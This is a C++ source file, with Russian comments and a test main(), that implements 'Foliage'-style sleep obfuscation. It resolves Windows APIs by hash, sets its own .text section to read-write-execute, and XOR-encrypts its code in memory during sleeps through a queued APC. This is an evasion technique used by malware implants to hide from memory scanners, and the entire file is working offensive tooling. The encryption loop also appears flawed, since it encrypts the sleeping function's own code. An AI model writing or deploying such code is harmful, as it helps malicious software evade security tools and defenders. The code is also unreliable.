#include "sleeping.h"
#include <windows.h>
#include <stdio.h>
#include <string.h>
#include "resolver.h"

static pGetModuleHandleW g_pGetModuleHandleW = nullptr;
static pGetCurrentThread g_pGetCurrentThread = nullptr;
static pVirtualProtect   g_pVirtualProtect   = nullptr;
static pQueueUserAPC     g_pQueueUserAPC     = nullptr;

// ===== InitSleeping =====
bool InitSleeping() {
    printf("[sleep] InitSleeping start\n");
    fflush(stdout);

    PVOID k32 = GetModuleBaseByHash(H_KERNEL32_DLL, false);
    if (!k32) { printf("[sleep] k32 null\n"); fflush(stdout); return false; }

    g_pGetModuleHandleW = (pGetModuleHandleW)GetExportByHash(k32, H_GETMODULEHANDLEW);
    g_pGetCurrentThread = (pGetCurrentThread)GetExportByHash(k32, H_GETCURRENTTHREAD);
    g_pVirtualProtect   = (pVirtualProtect)  GetExportByHash(k32, H_VIRTUALPROTECT);
    g_pQueueUserAPC     = (pQueueUserAPC)    GetExportByHash(k32, H_QUEUEUSERAPC);

    if (!g_pGetModuleHandleW || !g_pGetCurrentThread ||
        !g_pVirtualProtect || !g_pQueueUserAPC) return false;

    // .text -> RWX (один раз)
    HMODULE hSelf = g_pGetModuleHandleW(nullptr);
    auto* pDos = (PIMAGE_DOS_HEADER)hSelf;
    auto* pNt = (PIMAGE_NT_HEADERS)((BYTE*)hSelf + pDos->e_lfanew);
    auto* pSec = IMAGE_FIRST_SECTION(pNt);

    for (WORD i = 0; i < pNt->FileHeader.NumberOfSections; i++) {
        if (memcmp(pSec[i].Name, ".text", 5) == 0) {
            DWORD oldProtect = 0;
            g_pVirtualProtect((BYTE*)hSelf + pSec[i].VirtualAddress,
                              pSec[i].Misc.VirtualSize,
                              PAGE_EXECUTE_READWRITE, &oldProtect);
            printf("[sleep] .text -> RWX\n");
            fflush(stdout);
            break;
        }
    }

    printf("[sleep] InitSleeping ok\n");
    fflush(stdout);
    return true;
}

// ===== GetSelfImageInfo =====
SelfImageInfo GetSelfImageInfo() {
    SelfImageInfo info = {};
    if (!g_pGetModuleHandleW) return info;

    HMODULE hSelf = g_pGetModuleHandleW(nullptr);
    if (!hSelf) return info;

    auto* pDos = (PIMAGE_DOS_HEADER)hSelf;
    if (pDos->e_magic != IMAGE_DOS_SIGNATURE) return info;

    auto* pNt = (PIMAGE_NT_HEADERS)((BYTE*)hSelf + pDos->e_lfanew);
    if (pNt->Signature != IMAGE_NT_SIGNATURE) return info;

    auto* pSec = IMAGE_FIRST_SECTION(pNt);
    for (WORD i = 0; i < pNt->FileHeader.NumberOfSections; i++) {
        if (memcmp(pSec[i].Name, ".text", 5) == 0) {
            info.base        = (BYTE*)hSelf + pSec[i].VirtualAddress;
            info.size        = pSec[i].Misc.VirtualSize;
            info.entryRva    = pNt->OptionalHeader.AddressOfEntryPoint;
            info.numSections = pNt->FileHeader.NumberOfSections;
            return info;
        }
    }

    return info;
}

// ===== ObfuscateAPC =====
VOID CALLBACK ObfuscateAPC(ULONG_PTR dwParam) {
    ObfuscateParams* p = (ObfuscateParams*)dwParam;
    if (!p || !p->Base || p->Size == 0) return;

    BYTE* start = (BYTE*)p->Base;
    BYTE* end   = start + p->Size;
    BYTE* selfStart = (BYTE*)&ObfuscateAPC;
    BYTE* selfEnd   = selfStart + 0x1000;
    for (BYTE* q = start; q < end; q++) {
        if (q >= selfStart && q < selfEnd) continue;
        *q ^= p->Key;
    }
}

// ===== FoliageSleep =====
void FoliageSleep(DWORD sleepMs, PVOID base, SIZE_T size) {
    printf("[sleep] FoliageSleep ENTER\n");
    fflush(stdout);

    if (!g_pQueueUserAPC || !g_pGetCurrentThread) {
        Sleep(sleepMs);
        return;
    }
    if (!base || size == 0) {
        Sleep(sleepMs);
        return;
    }

    BYTE key = (BYTE)(GetTickCount64() & 0xFF);

    ObfuscateParams params = {};
    params.Base    = base;
    params.Size    = size;
    params.Key     = key;
    params.Encrypt = TRUE;

    HANDLE hThread = g_pGetCurrentThread();

    DWORD r = g_pQueueUserAPC(ObfuscateAPC, hThread, (ULONG_PTR)&params);
    if (r == 0) { Sleep(sleepMs); return; }

    HANDLE hEvent = CreateEventW(nullptr, TRUE, FALSE, nullptr);
    if (!hEvent) { Sleep(sleepMs); return; }

    ULONGLONG start = GetTickCount64();
    while (true) {
        ULONGLONG elapsed = GetTickCount64() - start;
        if (elapsed >= sleepMs) break;

        DWORD remaining = (DWORD)(sleepMs - elapsed);
        DWORD w = WaitForSingleObjectEx(hEvent, remaining, TRUE);
        if (w == WAIT_OBJECT_0) break;
    }

    CloseHandle(hEvent);

    params.Encrypt = FALSE;
    r = g_pQueueUserAPC(ObfuscateAPC, hThread, (ULONG_PTR)&params);

    HANDLE hEvent2 = CreateEventW(nullptr, TRUE, FALSE, nullptr);
    if (hEvent2) {
        WaitForSingleObjectEx(hEvent2, 0, TRUE);
        CloseHandle(hEvent2);
    }

    printf("[sleep] FoliageSleep EXIT\n");
    fflush(stdout);
}

// ===== main (тест) =====
int main() {
    setvbuf(stdout, nullptr, _IONBF, 0);

    printf("[main] START\n");

    if (!InitSleeping()) {
        printf("[main] InitSleeping FAIL\n");
        return 1;
    }

    SelfImageInfo self = GetSelfImageInfo();
    printf("[main] self.base=%p self.size=%llu\n",
           self.base, (unsigned long long)self.size);

    if (!self.base || self.size == 0) {
        printf("[main] bad image info\n");
        return 1;
    }

    for (int i = 0; i < 3; i++) {
        printf("[main] FoliageSleep #%d (5000 ms)\n", i + 1);
        FoliageSleep(5000, self.base, self.size);
        printf("[main] FoliageSleep #%d done\n", i + 1);
    }

    printf("[main] EXIT\n");
    return 0;
}